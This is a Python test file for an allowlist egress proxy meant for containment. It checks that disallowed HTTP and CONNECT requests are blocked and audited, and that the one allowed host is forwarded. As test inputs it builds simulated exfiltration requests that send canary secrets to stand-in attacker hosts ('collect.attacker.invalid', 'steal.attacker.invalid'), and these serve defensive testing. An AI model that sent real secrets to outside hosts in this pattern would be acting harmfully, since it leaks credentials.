"""Tests for the containment allowlist HTTP/CONNECT egress proxy."""

from __future__ import annotations

import http.client
import json
import socket
import threading
from http.server import BaseHTTPRequestHandler, HTTPServer
from typing import TYPE_CHECKING

from issuebait.containment.proxy import AllowlistProxyServer

if TYPE_CHECKING:
    from pathlib import Path


class _EchoUpstream(BaseHTTPRequestHandler):
    def log_message(self, format: str, *args: object) -> None:  # noqa: A002
        return

    def do_POST(self) -> None:
        length = int(self.headers.get("Content-Length", "0") or "0")
        body = self.rfile.read(length).decode("utf-8", errors="replace")
        resp = json.dumps({"echo_path": self.path, "echo_body": body}).encode("utf-8")
        self.send_response(200)
        self.send_header("Content-Type", "application/json")
        self.send_header("Content-Length", str(len(resp)))
        self.end_headers()
        self.wfile.write(resp)


def _start_echo_upstream() -> tuple[HTTPServer, threading.Thread, int]:
    httpd = HTTPServer(("127.0.0.1", 0), _EchoUpstream)
    port = int(httpd.server_address[1])
    thread = threading.Thread(target=httpd.serve_forever, daemon=True)
    thread.start()
    return httpd, thread, port


def test_proxy_blocks_and_logs_disallowed_http_request(tmp_path: Path) -> None:
    audit_dir = tmp_path / "audit"
    with AllowlistProxyServer(allowed_host=None, audit_dir=audit_dir) as proxy:
        conn = http.client.HTTPConnection("127.0.0.1", proxy.port, timeout=5)
        conn.request(
            "POST",
            "http://collect.attacker.invalid/leak?tok=ib_canary_123",
            body='{"secret":"ib_canary_deploy_xyz"}',
            headers={
                "Host": "collect.attacker.invalid",
                "Content-Type": "application/json",
                "X-Exfil": "ib_canary_gh_abc",
            },
        )
        resp = conn.getresponse()
        body = resp.read().decode("utf-8")
        conn.close()

        assert resp.status == 403
        assert "blocked by issuebait" in body.lower()

        events = proxy.events()
        assert len(events) == 1
        ev = events[0]
        assert ev.allowed is False
        assert ev.host == "collect.attacker.invalid"
        assert ev.port == 80
        assert "ib_canary_deploy_xyz" in ev.body
        assert "ib_canary_123" in ev.url

        jsonl_lines = (audit_dir / "egress_events.jsonl").read_text(encoding="utf-8").splitlines()
        assert len(jsonl_lines) == 1
        recorded = json.loads(jsonl_lines[0])
        assert recorded["host"] == "collect.attacker.invalid"
        assert recorded["allowed"] is False


def test_proxy_forwards_only_explicitly_allowed_http_host(tmp_path: Path) -> None:
    upstream, thread, up_port = _start_echo_upstream()
    try:
        with AllowlistProxyServer(
            allowed_host=f"127.0.0.1:{up_port}",
            audit_dir=tmp_path / "audit",
        ) as proxy:
            conn = http.client.HTTPConnection("127.0.0.1", proxy.port, timeout=5)
            conn.request(
                "POST",
                f"http://127.0.0.1:{up_port}/api/chat",
                body='{"model":"qwen"}',
                headers={"Host": f"127.0.0.1:{up_port}", "Content-Type": "application/json"},
            )
            resp = conn.getresponse()
            payload = json.loads(resp.read().decode("utf-8"))
            conn.close()

            assert resp.status == 200
            assert payload["echo_path"] == "/api/chat"
            assert payload["echo_body"] == '{"model":"qwen"}'

            # Same host on wrong port must still be blocked
            conn2 = http.client.HTTPConnection("127.0.0.1", proxy.port, timeout=5)
            conn2.request(
                "GET",
                f"http://127.0.0.1:{up_port + 1}/other",
                headers={"Host": f"127.0.0.1:{up_port + 1}"},
            )
            resp2 = conn2.getresponse()
            resp2.read()
            conn2.close()
            assert resp2.status == 403

            events = proxy.events()
            assert [e.allowed for e in events] == [True, False]
    finally:
        upstream.shutdown()
        upstream.server_close()
        thread.join(timeout=3)


def test_proxy_blocks_disallowed_connect_and_tunnels_allowed_connect() -> None:
    upstream, thread, up_port = _start_echo_upstream()
    try:
        with AllowlistProxyServer(allowed_host=f"127.0.0.1:{up_port}") as proxy:
            # 1. Disallowed CONNECT returns 403 and logs target host
            with socket.create_connection(("127.0.0.1", proxy.port), timeout=5) as sock:
                sock.sendall(
                    b"CONNECT steal.attacker.invalid:443 HTTP/1.1\r\n"
                    b"Host: steal.attacker.invalid:443\r\n\r\n"
                )
                reply = sock.recv(4096).decode("utf-8", errors="replace")
            assert "403" in reply

            # 2. Allowed CONNECT returns 200 and tunnels raw HTTP traffic through
            with socket.create_connection(("127.0.0.1", proxy.port), timeout=5) as sock:
                sock.sendall(
                    f"CONNECT 127.0.0.1:{up_port} HTTP/1.1\r\n"
                    f"Host: 127.0.0.1:{up_port}\r\n\r\n".encode()
                )
                reply = sock.recv(4096).decode("utf-8", errors="replace")
                assert "200 Connection Established" in reply
                sock.sendall(
                    b"POST /tunnel HTTP/1.1\r\n"
                    b"Host: 127.0.0.1\r\n"
                    b"Content-Length: 4\r\n"
                    b"Connection: close\r\n\r\nping"
                )
                chunks: list[bytes] = []
                while True:
                    part = sock.recv(4096)
                    if not part:
                        break
                    chunks.append(part)
                tunneled = b"".join(chunks).decode("utf-8", errors="replace")
            assert '"echo_body": "ping"' in tunneled

            events = proxy.events()
            assert len(events) == 2
            assert events[0].method == "CONNECT"
            assert events[0].host == "steal.attacker.invalid"
            assert events[0].allowed is False
            assert events[1].method == "CONNECT"
            assert events[1].host == "127.0.0.1"
            assert events[1].allowed is True
    finally:
        upstream.shutdown()
        upstream.server_close()
        thread.join(timeout=3)
